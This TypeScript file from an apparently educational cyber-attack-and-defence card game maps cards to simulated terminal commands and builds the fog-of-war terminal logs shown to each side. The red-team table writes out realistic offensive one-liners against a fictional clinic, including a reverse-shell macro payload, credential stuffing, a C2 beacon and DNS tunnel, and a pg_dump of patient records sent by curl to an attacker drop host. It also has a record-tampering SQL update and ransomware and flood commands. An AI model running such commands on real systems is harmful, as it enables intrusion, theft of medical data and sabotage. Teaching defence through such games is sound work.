import { BLUE_CARDS, RED_CARDS, VULNS_BY_SIM_ID } from '../engine/data';
import { AREAS, GameAction, GameState, PlayerSide } from '../engine/types';

export type TerminalLineTone = 'plain' | 'ok' | 'warn' | 'err' | 'info' | 'dim';

export interface TerminalLine {
  text: string;
  tone?: TerminalLineTone;
}

export interface TerminalEntry {
  id: number;
  side: PlayerSide;
  visibleTo: PlayerSide | 'both';
  round: number;
  cardId?: string;
  command: string;
  output: TerminalLine[];
}

/** Realistic Kali Linux offensive commands for all 55 Red Team cards (K1-K7) */
export const RED_CARD_COMMANDS: Record<string, string> = {
  // K1 — Reconnaissance
  'K1-01': 'googler --noprompt \'site:santavenera.lab filetype:pdf OR intitle:"index of"\'',
  'K1-02': 'theHarvester -d santavenera.lab -b all',
  'K1-03': 'sherlock --timeout 5 santavenera_staff && exiftool ./osint_photos/*.jpg',
  'K1-04': 'shodan search \'hostname:santavenera.lab OR org:"Clinica Santa Venera"\'',
  'K1-05': 'h8mail -t @santavenera.lab -c hibp_config.ini',
  'K1-06': 'curl -s "https://urlscan.io/api/v1/search/?q=domain:santavenera.lab" | jq .results[0]',
  'K1-07': 'xforce-cli --lookup santavenera.lab --enrich-cve',
  'K1-08': 'whois santavenera.lab && dig santavenera.lab ANY +short',
  'K1-09': 'nmap -sS -sV -p- vpn.santavenera.lab',
  'K1-10': 'dirb https://www.santavenera.lab /usr/share/wordlists/dirb/common.txt',
  'K1-11': 'wpscan --url https://www.santavenera.lab --enumerate vp,u',
  'K1-12': 'nikto -h https://referti.santavenera.lab',
  'K1-13': 'gvm-cli --gmp-username admin socket --xml "<start_task target=santavenera.lab/>"',
  'K1-14': 'recon-notes --physical --site "Clinica Santa Venera" --log-badges',
  'K1-15': 'voip-cli --call helpdesk@santavenera.lab --pretext survey',

  // K2 — Weaponization
  'K2-01': 'msfvenom -p windows/meterpreter/reverse_https LHOST=10.8.0.4 LPORT=443 -f vba -o referto_macro.docm',
  'K2-02': 'evilginx2 -p ./phishlets/santavenera-login.yaml -d santavenera-portal.org',
  'K2-03': 'rubberducky-encode -i payload_ehr.txt -o /media/usb/inject.bin',
  'K2-04': 'searchsploit -m exploits/linux/remote/vpn_rce_cve.py',
  'K2-05': 'grep "@santavenera.lab" /opt/breaches/combolist_2026.txt > creds_sv.txt',
  'K2-06': 'voiceclone-cli --sample director_clip.wav --script ./pretext_helpdesk.txt',

  // K3 — Delivery
  'K3-01': 'gophish-cli campaign launch --list all_staff.csv --template urgenza_hr.html',
  'K3-02': 'swaks --to primario@santavenera.lab --attach referto_macro.docm --server mail.santavenera.lab',
  'K3-03': 'curl -X POST -F "file=@referto_infetto.pdf" https://referti.santavenera.lab/upload',
  'K3-04': 'ops-log --drop-usb --zone "Sala Attesa" --label "Turni_Reparto_2026"',
  'K3-05': 'asterisk-cli -rx "originate SIP/helpdesk_sv extension pretext_reset"',
  'K3-06': 'proxmark3 -c "lf hid clone -r 2004a1b2c3" # badge clone corsia',
  'K3-07': 'sip-call --spoof direttore@santavenera.lab --audio ./deepfake_urgent.wav',

  // K4 — Exploitation
  'K4-01': 'msfconsole -q -x "use exploit/multi/handler; set LPORT 443; run"',
  'K4-02': 'msfconsole -q -x "use exploit/vpn/ssl_rce; set RHOSTS vpn.santavenera.lab; exploit"',
  'K4-03': 'python3 wp_plugin_rce.py --url https://www.santavenera.lab --cmd "id"',
  'K4-04': 'sqlmap -u "https://referti.santavenera.lab/view?id=1" --batch --dbs',
  'K4-05': 'hydra -C creds_sv.txt https-post-form "portal.santavenera.lab:/login:u=^USER^&p=^PASS^:F=err"',
  'K4-06': 'medusa -h iot-gw.santavenera.lab -u admin -p admin -M ssh',
  'K4-07': 'xfreerdp /v:rdp.santavenera.lab /u:operatore /p:Clinica2024!',
  'K4-08': 'ssh -i vendor_key.pem maint@gw-fornitore.santavenera.lab',
  'K4-09': 'powershell.exe -ep bypass -f \\\\10.8.0.4\\share\\dump_session.ps1',
  'K4-10': 'autorun-trigger --dev /dev/sdb1 --exec stage2_loader.exe',

  // K5 — Installation
  'K5-01': 'curl -s "https://www.santavenera.lab/uploads/.cache.php?c=whoami"',
  'K5-02': 'schtasks /create /tn "SvHealthSync" /tr "C:\\ProgramData\\svchost_upd.exe" /sc onlogon',
  'K5-03': 'linpeas.sh -a && sudo -l # privilege escalation -> SYSTEM/root',
  'K5-04': 'crackmapexec smb 10.10.20.0/24 -u admin -H $NTLM_HASH --exec-method wmiexec',
  'K5-05': 'wmic /node:ehr-db.santavenera.lab process call create "powershell -enc JAB..."',

  // K6 — Command & Control
  'K6-01': 'sliver-client --mtls c2.red-ops.net --beacon https://ehr.santavenera.lab --jitter 30s',
  'K6-02': 'dnscat2 --dns server=ns1.red-ops.net,domain=cdn-sv.net --secret=sv2026',
  'K6-03': 'mirai-c2 --botnet iot_sv_cams --scan-telnet --enroll-nodes 42',

  // K7 — Actions on Objectives
  'K7-01': 'psql -h ehr-db.santavenera.lab -U ehr_ro -c "SELECT * FROM cartelle_cliniche LIMIT 50;"',
  'K7-02': 'pg_dump -h ehr-db.santavenera.lab cartelle_cliniche | gzip | curl -T - https://drop.red-ops.net/dump.gz',
  'K7-03': 'wget -q https://www.santavenera.lab/backup/ehr_dump_2026.sql.gz',
  'K7-04': 'psql -h ehr-db.santavenera.lab -c "UPDATE cartelle_cliniche SET terapia=\'ERR\' WHERE active=true;"',
  'K7-05': 'sv-crypt --encrypt --target /mnt/ehr_storage --ext .locked --note RANSOM_NOTE.txt',
  'K7-06': 'hping3 --flood -S -p 443 prenotazioni.santavenera.lab',
  'K7-07': 'leak-site-cli --publish --org "Clinica Santa Venera" --countdown 48h',
  'K7-08': 'hugo-deploy --domain santavenera-news.org --post ./falso_comunicato.md',
  'K7-09': 'social-hijack --account @ClinicaSantaVenera --post ./disinfo_banner.txt',
};

/** Realistic Kali / Linux SOC defensive commands for all 36 Blue Team cards (BP/BD/BR) */
export const BLUE_CARD_COMMANDS: Record<string, string> = {
  // Prevention (BP)
  'BP-01': 'apt-get update && patch-ctl apply --critical --verify-cve',
  'BP-02': 'ansible-playbook hardening_sv.yml --tags "disable-default-creds,close-dir-index"',
  'BP-03': 'mfa-ctl enforce --scope vpn,ehr,social --fido2 --revoke-stale-tokens',
  'BP-04': 'modsecurity-ctl --mode Block --ruleset OWASP-CRS-4 --target www,referti',
  'BP-05': 'nft -f /etc/nftables/sv_segmentation.conf # isolate VLAN-MED & VLAN-IOT',
  'BP-06': 'rspamd-ctl --enable-sandbox --quarantine-macros --strict-dmarc',
  'BP-07': 'soc-awareness --launch-sim phishing_q2 --enroll-all-staff',
  'BP-08': 'helpdesk-policy --enforce-callback --out-of-band-verify --close V-PERS-2',
  'BP-09': 'usbguard set-default-policy block && badge-ctl audit-doors --close V-FIS-2',
  'BP-10': 'vendor-gw --enforce-ztna --revoke-shared-vpn --close V-FORN-1,V-FORN-2',
  'BP-11': 'pam-ctl --least-privilege --jit-elevation --block-lateral-k5-k7',
  'BP-12': 'pgcrypto-ctl --enable-tde --encrypt-table cartelle_cliniche --kms-hsm',
  'BP-13': 'borg create --immutable /mnt/offline-vault::ehr-{now} /var/lib/ehr',
  'BP-14': 'clinic-comms --broadcast-prebunking "Nessuna richiesta dati via SMS/email"',

  // Detection (BD)
  'BD-01': 'wazuh-ctl status && siem-correlate --enable-soc-boost +1',
  'BD-02': 'suricata -c /etc/suricata/suricata.yaml -i eth0 --detect-scans',
  'BD-03': 'goaccess /var/log/nginx/access.log --alert-on "dirb|nikto|wpscan"',
  'BD-04': 'edr-agent --realtime-monitor --block-injection --telemetry full',
  'BD-05': 'dlp-ehr --watch-queries --alert-bulk-export --threshold 10rows/min',
  'BD-06': 'dnstwist --registered santavenera.lab && social-watch --brand SantaVenera',
  'BD-07': 'cctv-soc --link-badge-logs --enable-physical-boost +1',
  'BD-08': 'soc-hotline --enable-internal-report --boost +1',
  'BD-09': 'xforce-feed --pull-iocs --inspect-threat-queue --reorder',
  'BD-10': 'hibp-domain-check --domain santavenera.lab --force-pw-reset-if-pwned',
  'BD-11': 'openvas-cli --internal-va --scan-surface santavenera.lab',
  'BD-12': 'pentest-audit --scope all --enumerate-vulns --intel-adversary',
  'BD-13': 'honeypot-ehr --deploy-decoy-record "Paziente_Civetta_00" --trap-k7',

  // Response (BR)
  'BR-01': 'ir-playbook --activate-dual-defense --combine-primaries',
  'BR-02': 'edr-agent isolate-host --drop-network --purge-k4',
  'BR-03': 'velociraptor hunt --artifact Linux.Detection.Chain --eradicate',
  'BR-04': 'keycloak-cli --rotate-all-secrets --revoke-i-cred --kill-sessions',
  'BR-05': 'borg extract /mnt/offline-vault::ehr-latest --restore-ehr --clear-ransomware',
  'BR-06': 'gdpr-cli --notify-garante --art33 --within-72h --seal-report',
  'BR-07': 'clinic-comms --verified-advisory --restore-patient-trust',
  'BR-08': 'registrar-abuse --takedown-lookalike santavenera-portal.org --sinkhole-dns',
  'BR-09': 'social-sec --lock-official-account --publish-official-denial',
};

function vulnLabel(simId: string | null | undefined): string {
  if (!simId) return 'UNKNOWN';
  if (simId === 'SAFE') return 'SAFE (nessuna vulnerabilità)';
  const v = VULNS_BY_SIM_ID[simId];
  return v ? `${v.id} (${v.name})` : simId;
}

/**
 * Generates realistic Kali terminal command + dynamic output entries by diffing
 * the real game state BEFORE (`prev`) and AFTER (`next`) an action is applied.
 * Strictly enforces Fog-of-War via `visibleTo`.
 */
export function buildTerminalEntries(
  prev: GameState,
  action: GameAction,
  next: GameState,
  nextId: () => number
): TerminalEntry[] {
  const entries: TerminalEntry[] = [];
  const round = prev.round;

  // 1. RED K1 RECONNAISSANCE
  if (action.type === 'RED_USA_K1') {
    const c = RED_CARDS[action.cardId];
    if (!c) return entries;
    const baseCmd = RED_CARD_COMMANDS[c.id] || c.command || `recon-tool ${c.id.toLowerCase()} santavenera.lab`;
    const targetSuffix = action.targetAreas?.length ? ` --target ${action.targetAreas.join(',')}` : '';
    const cmd = `${baseCmd}${targetSuffix}`;

    const out: TerminalLine[] = [];
    const newlyRevealed = AREAS.filter((a) => !prev.superficie[a].vistaDalRed && next.superficie[a].vistaDalRed);
    const newlyGainedClues = next.red.indizi.filter((cl) => !prev.red.indizi.includes(cl));
    const wafActive = prev.blue.slot.some((s) => BLUE_CARDS[s.id]?.waf);

    if (c.webtool && wafActive) {
      out.push({ text: '[-] HTTP/1.1 403 Forbidden — Request dropped by WAF (BP-04)', tone: 'err' });
      out.push({ text: '[!] No surface data returned from WEB perimeter', tone: 'warn' });
    } else {
      if (newlyRevealed.length > 0) {
        for (const a of newlyRevealed) {
          const v = next.superficie[a].vulnId;
          out.push({
            text: v === 'SAFE' ? `[*] Area ${a}: ${vulnLabel(v)}` : `[+] Area ${a}: FOUND ${vulnLabel(v)}`,
            tone: v === 'SAFE' ? 'dim' : 'ok',
          });
        }
      }
      if (newlyGainedClues.length > 0) {
        out.push({ text: `[+] Intel gathered: ${newlyGainedClues.join(', ')}`, tone: 'ok' });
      }
      if (c.xforce) {
        out.push({ text: '[+] IBM X-Force CVE dossier loaded: +1 Attack bonus armed', tone: 'info' });
      }
      if (out.length === 0) {
        out.push({ text: `[*] Scan completed on santavenera.lab (cost: ${prev.red.risorse - next.red.risorse} res)`, tone: 'info' });
      }
    }

    // Secret Red recon stays visible ONLY to Red!
    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      cardId: c.id,
      command: cmd,
      output: out,
    });

    // If WAF blocked a web scan OR an active scan left a visible red cube on an area, Blue SOC gets a real IDS/WAF log!
    const newCubes = AREAS.filter((a) => !prev.superficie[a].cubettoRosso && next.superficie[a].cubettoRosso);
    if (c.webtool && wafActive) {
      entries.push({
        id: nextId(),
        side: 'Blue',
        visibleTo: 'both',
        round,
        cardId: 'BP-04',
        command: 'tail -n 3 /var/log/modsecurity/audit.log',
        output: [
          { text: '[!] WAF ALERT: Blocked automated web probe targeting santavenera.lab', tone: 'warn' },
          { text: '[+] Action: 403 DROP · Surface exposure prevented', tone: 'ok' },
        ],
      });
    } else if (c.active && newCubes.length > 0) {
      entries.push({
        id: nextId(),
        side: 'Blue',
        visibleTo: 'Blue',
        round,
        command: 'suricata-cli --alerts --last 1',
        output: [
          { text: `[!] ANOMALY DETECTED: External probe activity on area ${newCubes.join(', ')}`, tone: 'warn' },
          { text: '[*] Telemetry marker (CUBO) placed on clinical DMZ switchboard', tone: 'info' },
        ],
      });
    }

    return entries;
  }

  // 2. RED PLAYS CARD (K2-K7)
  if (action.type === 'RED_GIOCA_CARTA') {
    const cid = prev.red.mano[action.handIndex];
    const c = cid ? RED_CARDS[cid] : null;
    if (!c) return entries;

    const cmd = RED_CARD_COMMANDS[c.id] || `exploit-exec --module ${c.id.toLowerCase()} santavenera.lab`;
    const isAttack = next.fase === 'RISPOSTA_BLUE' && next.attaccoInCorso;

    if (isAttack && next.attaccoInCorso) {
      // Red sees its own offensive command & payload dispatch
      entries.push({
        id: nextId(),
        side: 'Red',
        visibleTo: 'Red',
        round,
        cardId: c.id,
        command: cmd,
        output: [
          { text: `[*] Dispatching payload [${c.id}] ${c.name} -> santavenera.lab`, tone: 'warn' },
          {
            text: `[*] Attack score: ${next.attaccoInCorso.punteggio} · Traces: ${next.attaccoInCorso.tracce.join(', ')}`,
            tone: 'info',
          },
          { text: '[*] Awaiting target response...', tone: 'dim' },
        ],
      });

      // Blue sees ONLY its own SOC intrusion alert on the Blue terminal
      entries.push({
        id: nextId(),
        side: 'Blue',
        visibleTo: 'Blue',
        round,
        cardId: c.id,
        command: 'wazuh-alert --live --inbound',
        output: [
          { text: `[!] INBOUND ATTACK DETECTED: [${c.id}] ${c.name}`, tone: 'err' },
          {
            text: `[*] Severity score: ${next.attaccoInCorso.punteggio} · Observed traces: ${next.attaccoInCorso.tracce.join(', ')}`,
            tone: 'warn',
          },
          { text: '[*] Awaiting SOC defensive response...', tone: 'dim' },
        ],
      });
    } else {
      // Secret setup / Kill Chain prep (e.g. K2) -> STRICTLY hidden from Blue!
      entries.push({
        id: nextId(),
        side: 'Red',
        visibleTo: 'Red',
        round,
        cardId: c.id,
        command: cmd,
        output: [
          { text: `[+] Module ${c.id} (${c.name}) staged in offensive chain`, tone: 'ok' },
          ...(c.unlocks.length > 0
            ? [{ text: `[*] Unlocked next vectors: ${c.unlocks.join(', ')}`, tone: 'info' as TerminalLineTone }]
            : []),
        ],
      });
    }
    return entries;
  }

  // 3. BLUE PLAYS CARD (Slot or Instant)
  if (action.type === 'BLUE_GIOCA_CARTA') {
    const cid = prev.blue.mano[action.handIndex];
    const b = cid ? BLUE_CARDS[cid] : null;
    if (!b) return entries;

    let cmd = BLUE_CARD_COMMANDS[b.id] || `soc-ctl apply --control ${b.id.toLowerCase()}`;
    if (action.targetArea) cmd += ` --area ${action.targetArea}`;
    if (action.targetAreas?.length) cmd += ` --areas ${action.targetAreas.join(',')}`;
    if (action.targetPile) cmd += ` --queue K${action.targetPile}`;
    if (action.targetPatientIds?.length) cmd += ` --patients ${action.targetPatientIds.length}`;

    // Covered slot deployment -> STRICTLY hidden from Red!
    if (b.play === 'slot') {
      const slotNum = next.blue.slot.length;
      const out: TerminalLine[] = [
        { text: `[+] Control [${b.id}] ${b.name} armed in SLOT #${slotNum} (covert)`, tone: 'ok' },
      ];
      if (b.checklist.length > 0) {
        out.push({ text: `[*] Monitoring traces: ${b.checklist.join(', ')} · Defense score: ${b.score ?? 'SUPP +1'}`, tone: 'info' });
      }
      const newlyClosed = AREAS.filter((a) => !prev.superficie[a].chiusa && next.superficie[a].chiusa);
      if (newlyClosed.length > 0) {
        out.push({ text: `[+] Auto-remediated area: ${newlyClosed.join(', ')}`, tone: 'ok' });
      }
      entries.push({
        id: nextId(),
        side: 'Blue',
        visibleTo: 'Blue',
        round,
        cardId: b.id,
        command: cmd,
        output: out,
      });
      return entries;
    }

    // Instant Blue action
    const out: TerminalLine[] = [];
    const isPrivateIntel = b.va > 0 || b.ti || b.id === 'BD-12' || b.id === 'BD-10';
    const newlyClosed = AREAS.filter((a) => !prev.superficie[a].chiusa && next.superficie[a].chiusa);
    const newlySeenBlue = AREAS.filter((a) => !prev.superficie[a].vistaDalBlue && next.superficie[a].vistaDalBlue);

    if (newlyClosed.length > 0) {
      for (const a of newlyClosed) {
        out.push({ text: `[+] Remediated & CLOSED ${a}: ${vulnLabel(next.superficie[a].vulnId)}`, tone: 'ok' });
      }
    }
    if (newlySeenBlue.length > 0) {
      for (const a of newlySeenBlue) {
        out.push({ text: `[*] Audit ${a}: ${vulnLabel(next.superficie[a].vulnId)}`, tone: 'info' });
      }
    }
    if (prev.ransomwareAttivo && !next.ransomwareAttivo) {
      out.push({ text: '[+] EHR restored from immutable offline backup — Ransomware neutralized!', tone: 'ok' });
    }
    if (prev.notifichePendenti.length > next.notifichePendenti.length) {
      out.push({ text: '[+] GDPR Art. 33 breach notification filed with Garante (fine avoided)', tone: 'ok' });
    }
    if (prev.red.catena.length > next.red.catena.length) {
      out.push({ text: '[+] Threat hunt succeeded: 1 active adversary artifact eradicated', tone: 'ok' });
    }
    if (prev.red.indizi.includes('I-CRED') && !next.red.indizi.includes('I-CRED')) {
      out.push({ text: '[+] Credentials rotated — compromised tokens (I-CRED) invalidated', tone: 'ok' });
    }
    if (b.id === 'BD-12') {
      out.push({ text: '[+] Pentest report delivered — adversary active vectors exposed for this round', tone: 'ok' });
    }
    if (out.length === 0) {
      out.push({ text: `[+] Executed [${b.id}] ${b.name}`, tone: 'ok' });
    }

    entries.push({
      id: nextId(),
      side: 'Blue',
      visibleTo: isPrivateIntel ? 'Blue' : 'both',
      round,
      cardId: b.id,
      command: cmd,
      output: out,
    });
    return entries;
  }

  // 4. BLUE RESPONDS TO ATTACK
  if (action.type === 'BLUE_RISPONDI' && prev.attaccoInCorso) {
    const atk = prev.attaccoInCorso;
    const atkCard = RED_CARDS[atk.cardId];
    const blocked = next.red.scarti.length > prev.red.scarti.length;

    const primaryIds = action.primaries
      .map((p) => {
        if (p.source === 'slot') {
          return prev.blue.slot.find((s) => s.uid === p.slotUid)?.id;
        }
        return prev.blue.mano[p.handIndex];
      })
      .filter((x): x is string => Boolean(x));

    const cmd =
      primaryIds.length > 0
        ? primaryIds.map((id) => BLUE_CARD_COMMANDS[id] || `soc-defend --card ${id}`).join(' && ')
        : 'soc-defend --respond';

    const blueOut: TerminalLine[] = [];
    if (blocked) {
      blueOut.push({
        text: `[+] ATTACK BLOCKED: ${atk.cardId} (${atkCard?.name ?? ''}) neutralized by ${primaryIds.join(' + ')}`,
        tone: 'ok',
      });
      if (prev.red.indizi.includes('I-CRED') && !next.red.indizi.includes('I-CRED')) {
        blueOut.push({ text: '[+] Side-effect: Stolen credentials (I-CRED) revoked', tone: 'info' });
      }
      if (prev.red.catena.length > next.red.catena.length) {
        blueOut.push({ text: '[+] Host isolated: adversary persistence purged', tone: 'info' });
      }
    } else {
      blueOut.push({
        text: `[-] DEFENSE INSUFFICIENT against ${atk.cardId} (score ${atk.punteggio}) — BREACH!`,
        tone: 'err',
      });
      const deltaFatt = next.fatturato - prev.fatturato;
      if (deltaFatt < 0) {
        blueOut.push({ text: `[!] Clinical revenue impact: ${deltaFatt} (Fatturato: ${next.fatturato}/25)`, tone: 'err' });
      }
    }

    entries.push({
      id: nextId(),
      side: 'Blue',
      visibleTo: 'both',
      round,
      cardId: primaryIds[0],
      command: cmd,
      output: blueOut,
    });

    // Matching outcome feedback on Red's terminal
    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'both',
      round,
      cardId: atk.cardId,
      command: `# result: ${atk.cardId} -> santavenera.lab`,
      output: blocked
        ? [
            { text: `[-] CONNECTION RESET BY PEER — Blocked by ${primaryIds.join(' + ')}`, tone: 'err' },
            { text: '[-] Exploit discarded', tone: 'warn' },
          ]
        : [
            { text: `[+] PERIMETER BREACHED — ${atk.cardId} succeeded despite Blue response`, tone: 'ok' },
            { text: `[*] Target Fatturato now: ${next.fatturato}/25`, tone: 'info' },
          ],
    });
    return entries;
  }

  // 5. BLUE PASSES RESPONSE (UNBLOCKED BREACH)
  if (action.type === 'BLUE_PASSA_RISPOSTA' && prev.attaccoInCorso) {
    const atk = prev.attaccoInCorso;
    const atkCard = RED_CARDS[atk.cardId];
    const deltaFatt = next.fatturato - prev.fatturato;

    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'both',
      round,
      cardId: atk.cardId,
      command: `# result: ${atk.cardId} -> santavenera.lab`,
      output: [
        { text: `[+] EXPLOIT SUCCEEDED (no mitigation) — ${atkCard?.name ?? atk.cardId}`, tone: 'ok' },
        ...(deltaFatt < 0
          ? [{ text: `[+] Direct impact: ${deltaFatt} Fatturato (${next.fatturato}/25 remaining)`, tone: 'ok' as TerminalLineTone }]
          : []),
        ...(next.ransomwareAttivo && !prev.ransomwareAttivo
          ? [{ text: '[+] RANSOMWARE ENCRYPTION ACTIVE (-2 Fatturato/round)', tone: 'warn' as TerminalLineTone }]
          : []),
      ],
    });

    entries.push({
      id: nextId(),
      side: 'Blue',
      visibleTo: 'both',
      round,
      cardId: atk.cardId,
      command: 'journalctl -u santavenera-soc --priority=crit -n 2',
      output: [
        { text: `[!] CRITICAL BREACH: Unmitigated ${atk.cardId} (${atkCard?.name ?? ''})`, tone: 'err' },
        { text: `[!] System integrity: Fatturato ${next.fatturato}/25 · GDPR pending: ${next.notifichePendenti.length}`, tone: 'warn' },
      ],
    });
    return entries;
  }

  // 6. RED SELECTS TARGET PATIENTS FOR DATA BREACH
  if (action.type === 'RED_SCEGLI_PAZIENTI') {
    const names = action.patientIds.map((pid) => prev.pazienti.find((p) => p.id === pid)?.shortName ?? pid);
    const leftCount = next.pazientiUsciti - prev.pazientiUsciti;
    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      command: `ehr-exfil --records ${names.map((n) => `"${n}"`).join(',')}`,
      output: [
        { text: `[+] Compromised patient records: ${names.join(', ')}`, tone: 'ok' },
        ...(leftCount > 0
          ? [{ text: `[+] ${leftCount} patient(s) lost trust and left Clinica Santa Venera!`, tone: 'warn' as TerminalLineTone }]
          : []),
      ],
    });
    entries.push({
      id: nextId(),
      side: 'Blue',
      visibleTo: 'Blue',
      round,
      command: 'dlp-ehr --incident-report --last',
      output: [
        { text: `[!] DATA BREACH ALERT: Patient records compromised (${names.join(', ')})`, tone: 'err' },
        ...(leftCount > 0
          ? [{ text: `[!] ${leftCount} patient(s) withdrew trust and left the clinic`, tone: 'warn' as TerminalLineTone }]
          : []),
      ],
    });
    return entries;
  }

  // 7. RED CVE FREE AREA PEEK (Red-only!)
  if (action.type === 'EVENTO_SCEGLI_AREA') {
    const v = next.superficie[action.area].vulnId;
    entries.push({
      id: nextId(),
      side: 'Red',
      visibleTo: 'Red',
      round,
      command: `cve-scanner --advisory-2026 --target-area ${action.area}`,
      output: [{ text: `[+] Area ${action.area}: ${vulnLabel(v)}`, tone: v === 'SAFE' ? 'dim' : 'ok' }],
    });
    return entries;
  }

  return entries;
}
